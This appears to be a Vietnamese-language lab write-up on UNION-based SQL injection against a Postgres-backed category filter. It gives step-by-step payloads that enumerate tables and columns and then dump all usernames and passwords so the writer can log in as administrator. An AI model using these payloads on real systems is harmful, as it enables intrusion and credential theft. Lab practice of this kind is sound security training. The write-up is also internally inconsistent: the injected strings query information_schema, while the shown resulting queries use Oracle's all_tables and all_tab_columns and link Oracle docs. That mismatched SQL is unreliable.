# **Lab 5: SQL injection attack, listing the database contents on non-Oracle databases**

### **Mô tả ngắn gọn**

Bài lab này chứa lỗ hổng SQL injection trong bộ lọc danh mục sản phẩm. Kết quả từ truy vấn được trả về trong phản hồi của ứng dụng, nên bạn có thể sử dụng tấn công UNION để truy xuất dữ liệu từ các bảng khác.

Ứng dụng có chức năng đăng nhập, và cơ sở dữ liệu chứa một bảng lưu tên người dùng và mật khẩu. Bạn cần xác định tên bảng này và các cột của nó, sau đó truy xuất nội dung bảng để lấy tên người dùng và mật khẩu của tất cả người dùng.

Để giải bài lab, hãy đăng nhập với tư cách là người dùng `administrator`.

### **Bước 1: Tìm bảng users**

Cơ sở dữ liệu ở đây là Postgres (xác định bằng cách tiêm `' UNION SELECT null,version()--`), và thông tin về các bảng được lưu trong bảng information_schema.tables. Trong [tài liệu liên quan](https://docs.oracle.com/en/database/oracle/oracle-database/21/refrn/ALL_TABLES.html#GUID-6823CD28-0681-468E-950B-966C6F71325D) có liệt kê các cột có sẵn; ta quan tâm tới `table_name`. Vì vậy ta tiêm `' UNION SELECT table_name, null from information_schema.tables--` vào tham số để tạo thành truy vấn sau.

Ở đây, ta sẽ dùng một category không hợp lệ để không có các bài viết trả về và chỉ có kết quả của truy vấn tấn công xuất hiện (Picture1):

```sql
SELECT * FROM someTable WHERE category='A' UNION SELECT table_name, null from all_tables--'`
```

![A screenshot](./images/Picture2.png)

### **Bước 2: Liệt kê các cột trong bảng này**

[all_tab_columns](https://docs.oracle.com/en/database/oracle/oracle-database/21/refrn/ALL_TAB_COLUMNS.html#GUID-F218205C-7D76-4A83-8691-BFD2AD372B63) chứa thông tin về các cột của từng bảng, đặc biệt là cột `column_name`. Chuỗi tiêm đúng là: `' UNION SELECT column_name, null from information_schema.columns WHERE table_name = 'users_tdjtsy'--` sẽ tạo thành truy vấn:

 ```sql
SELECT * FROM someTable WHERE category='A' UNION SELECT column_name, null from all_tab_columns WHERE table_name = 'users_tdjtsy'--
```

![A screenshot](./images/Picture3.png)

### **Bước 3: Liệt kê tất cả username và password**

Bây giờ ta đã có đủ thông tin để lấy tên người dùng và mật khẩu. Tiêm: `' UNION SELECT username_agxhiu, password_xdtyos FROM users_tdjtsy--` tạo thành truy vấn:

```sql
SELECT * FROM someTable WHERE category='A' UNION SELECT username_agxhiu, password_xdtyos FROM users_tdjtsy--
```

![A screenshot](./images/Picture4.png)

Cuối cùng ta sẽ dùng thông tin đó để đăng nhập và giải bài lab.

### **Kết quả:**

![A screenshot](./images/Picture5.png)